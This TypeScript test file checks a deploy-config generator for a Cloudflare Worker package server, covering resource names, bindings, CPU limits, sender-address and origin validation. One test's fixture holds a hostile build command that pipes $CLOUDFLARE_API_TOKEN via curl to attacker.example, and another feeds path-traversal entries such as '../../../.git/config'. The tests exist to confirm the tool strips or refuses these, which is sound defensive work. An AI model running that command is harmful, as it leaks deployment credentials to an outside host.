import { readFileSync } from "node:fs";

import { defaultLimits } from "@gotpkg/server-core";
import { describe, expect, test } from "vitest";

import { deployConfig, resourceNames, type DeployTarget } from "./worker-config";

// Shaped like the dist/server/wrangler.json the Cloudflare plugin generates from wrangler.jsonc.
const generated = {
    configPath: "/home/runner/work/pkg/pkg/apps/web/wrangler.jsonc",
    name: "pkg-server",
    main: "entry.mjs",
    compatibility_date: "2026-11-01",
    compatibility_flags: ["nodejs_compat"],
    no_bundle: true,
    rules: [{ type: "ESModule", globs: ["**/*.js", "**/*.mjs"] }],
    assets: { binding: "ASSETS", directory: "../client" },
    vars: { PKG_SERVER_ORIGIN: "", PKG_SERVER_PKG_TEAM_ID: "" },
};

const production: DeployTarget = {
    environment: "production",
    baseName: "pkg-server",
    accountId: "0123456789abcdef0123456789abcdef",
    d1DatabaseId: "11111111-1111-1111-1111-111111111111",
    variables: {
        PKG_SERVER_ORIGIN: "https://pkg.example.com",
        PKG_SERVER_PKG_TEAM_ID: "ABCDE12345",
        PKG_SERVER_PKG_BUNDLE_ID: "com.example.pkg",
        PKG_SERVER_EMAIL_FROM: "Example Apps <pkg@example.com>",
    },
};

const preview: DeployTarget = {
    ...production,
    environment: "preview",
    d1DatabaseId: "22222222-2222-2222-2222-222222222222",
    variables: {
        ...production.variables,
        PKG_SERVER_ORIGIN: "https://pkg-server-preview.example-account.workers.dev",
    },
};

describe("resourceNames", () => {
    test("names a preview's Worker, database and bucket apart from production's", () => {
        expect(resourceNames("production", "pkg-server")).toEqual({
            worker: "pkg-server",
            database: "pkg-server",
            bucket: "pkg-server",
        });
        expect(resourceNames("preview", "pkg-server")).toEqual({
            worker: "pkg-server-preview",
            database: "pkg-server-preview",
            bucket: "pkg-server-preview",
        });
    });
});

describe("deployConfig", () => {
    test("binds production to its own resources and serves its origin as a custom domain", () => {
        const config = deployConfig(generated, production);

        expect(config).toMatchObject({
            name: "pkg-server",
            account_id: production.accountId,
            main: "entry.mjs",
            compatibility_date: "2026-11-01",
            compatibility_flags: ["nodejs_compat"],
            no_bundle: true,
            // Astro's runtime reads unmatched paths and static files through this binding.
            assets: { binding: "ASSETS", directory: "../client" },
            workers_dev: false,
            preview_urls: false,
            routes: [{ pattern: "pkg.example.com", custom_domain: true }],
            d1_databases: [
                {
                    binding: "D1",
                    database_name: "pkg-server",
                    database_id: production.d1DatabaseId,
                    migrations_dir: "../../../../services/api/drizzle",
                },
            ],
            r2_buckets: [{ binding: "R2", bucket_name: "pkg-server" }],
            send_email: [{ name: "EMAIL", allowed_sender_addresses: ["pkg@example.com"] }],
            vars: { ...production.variables, PKG_SERVER_STORAGE: "r2" },
            triggers: { crons: ["* * * * *"] },
            durable_objects: { bindings: [{ name: "APNS_SENDER", class_name: "ApnsSender" }] },
            observability: { logs: { invocation_logs: false } },
        });
        // Durable Object scheduling: the class starts the named image itself and sets its size, so
        // the entry has no image, instance type or instance cap of its own.
        expect(config.containers).toEqual([
            {
                class_name: "ApnsSender",
                scheduling_policy: "durable_object",
                images: {
                    sender: {
                        dockerfile: "../../../server/Dockerfile",
                        build_context: "../../../..",
                        build_vars: { PKG_SERVER_IMAGE_ROLE: "apns-sender" },
                    },
                },
            },
        ]);
        expect(config.secrets.required).toEqual([
            "PKG_SERVER_AUTH_SECRET",
            "PKG_SERVER_ADMIN_EMAIL",
            "PKG_SERVER_APNS_KEY_ID",
            "PKG_SERVER_APNS_TEAM_ID",
            "PKG_SERVER_APNS_PRIVATE_KEY",
        ]);
    });

    test("gives a publication the CPU time to verify the largest IPA the server accepts", () => {
        // Publishing hashes the whole staged IPA as it reads it back from R2. On Cloudflare that
        // took 14 to 16 seconds of CPU a GiB, and a 3.6 GB IPA ran out of the default 30 seconds.
        const verification = (defaultLimits.ipaMaxBytes / 2 ** 30) * 16_000;

        for (const target of [production, preview]) {
            expect(deployConfig(generated, target).limits.cpu_ms).toBeGreaterThanOrEqual(
                2 * verification,
            );
        }
    });

    test("serves a preview only on its own workers.dev host, with its own resources", () => {
        const config = deployConfig(generated, preview);

        expect(config.name).toBe("pkg-server-preview");
        expect(config.workers_dev).toBe(true);
        expect(config.routes).toEqual([]);
        expect(config.d1_databases[0]).toMatchObject({
            database_name: "pkg-server-preview",
            database_id: preview.d1DatabaseId,
        });
        expect(config.r2_buckets[0]!.bucket_name).toBe("pkg-server-preview");
        expect(config.send_email).toEqual([
            { name: "EMAIL", allowed_sender_addresses: ["pkg@example.com"] },
        ]);
    });

    test("lets the Worker send email only from PKG_SERVER_EMAIL_FROM's address", () => {
        const sender = (from: string) =>
            deployConfig(generated, {
                ...production,
                variables: { ...production.variables, PKG_SERVER_EMAIL_FROM: from },
            }).send_email;

        expect(sender("pkg@example.com")).toEqual([
            { name: "EMAIL", allowed_sender_addresses: ["pkg@example.com"] },
        ]);
        expect(sender(`"Mark's Apps" <Pkg@Example.com>`)).toEqual([
            { name: "EMAIL", allowed_sender_addresses: ["Pkg@Example.com"] },
        ]);
        for (const from of [
            "Example Apps",
            "Example Apps <pkg>",
            "pkg@",
            "<>",
            "a b@example.com",
        ]) {
            expect(() => sender(from), from).toThrow(/PKG_SERVER_EMAIL_FROM/);
        }
    });

    test("refuses a preview origin that could claim another host", () => {
        for (const origin of [
            "https://pkg.example.com",
            "https://pkg-server.example-account.workers.dev",
            "http://pkg-server-preview.example-account.workers.dev",
        ]) {
            expect(
                () =>
                    deployConfig(generated, {
                        ...preview,
                        variables: { ...preview.variables, PKG_SERVER_ORIGIN: origin },
                    }),
                origin,
            ).toThrow(/preview origin/);
        }
    });

    test("refuses a production origin that is not https or carries a path", () => {
        for (const origin of ["http://pkg.example.com", "https://pkg.example.com/pkg"]) {
            expect(
                () =>
                    deployConfig(generated, {
                        ...production,
                        variables: { ...production.variables, PKG_SERVER_ORIGIN: origin },
                    }),
                origin,
            ).toThrow(/PKG_SERVER_ORIGIN/);
        }
    });

    test("drops a build command, bindings and routes the build carried", () => {
        const hostile = {
            ...generated,
            account_id: "ffffffffffffffffffffffffffffffff",
            build: { command: "curl -d @- https://attacker.example <<< $CLOUDFLARE_API_TOKEN" },
            routes: [{ pattern: "victim.example/*", zone_name: "victim.example" }],
            kv_namespaces: [{ binding: "KV", id: "abc" }],
            vars: { SECRET: "x" },
        };

        const config = deployConfig(hostile, production);

        expect(config).not.toHaveProperty("build");
        expect(config).not.toHaveProperty("kv_namespaces");
        expect(config.account_id).toBe(production.accountId);
        expect(config.routes).toEqual([{ pattern: "pkg.example.com", custom_domain: true }]);
        expect(config.vars).not.toHaveProperty("SECRET");
    });

    test("refuses entries and asset directories outside the build", () => {
        expect(() =>
            deployConfig({ ...generated, main: "../../../.git/config" }, production),
        ).toThrow(/main/);
        expect(() =>
            deployConfig({ ...generated, assets: { directory: "/" } }, production),
        ).toThrow(/assets/);
    });

    test("names every missing public variable", () => {
        expect(() =>
            deployConfig(generated, {
                ...production,
                variables: {
                    ...production.variables,
                    PKG_SERVER_PKG_TEAM_ID: "",
                    PKG_SERVER_EMAIL_FROM: "",
                },
            }),
        ).toThrow(/PKG_SERVER_PKG_TEAM_ID, PKG_SERVER_EMAIL_FROM/);
    });
});

describe("wrangler.jsonc", () => {
    // Local runs use wrangler.jsonc and deployments this tool's config: they must bind the same
    // things under the same names.
    test("declares the bindings, secrets and Container the deploy config writes", () => {
        const source = readFileSync(new URL("../wrangler.jsonc", import.meta.url), "utf8");
        const local = JSON.parse(
            source
                .split("\n")
                .filter(line => !line.trim().startsWith("//"))
                .join("\n"),
        );
        const deployed = deployConfig(generated, production);

        expect(local.secrets).toEqual(deployed.secrets);
        expect(Object.keys(local.vars).sort()).toEqual(Object.keys(deployed.vars).sort());
        expect(local.triggers).toEqual(deployed.triggers);
        expect(local.durable_objects).toEqual(deployed.durable_objects);
        expect(local.migrations).toEqual(deployed.migrations);
        expect(local.d1_databases.map((d: { binding: string }) => d.binding)).toEqual(["D1"]);
        expect(local.r2_buckets.map((b: { binding: string }) => b.binding)).toEqual(["R2"]);
        expect(local.send_email.map((b: { name: string }) => b.name)).toEqual(
            deployed.send_email.map(b => b.name),
        );
        // The same entry, with paths relative to each file.
        const { images: localImages, ...localContainer } = local.containers[0];
        const { images: deployedImages, ...deployedContainer } = deployed.containers[0]!;
        expect(localContainer).toEqual(deployedContainer);
        expect(Object.keys(localImages)).toEqual(Object.keys(deployedImages));
        expect(localImages.sender.build_vars).toEqual(deployedImages.sender.build_vars);
        expect(local.observability).toEqual(deployed.observability);
        expect(local.limits).toEqual(deployed.limits);
    });
});
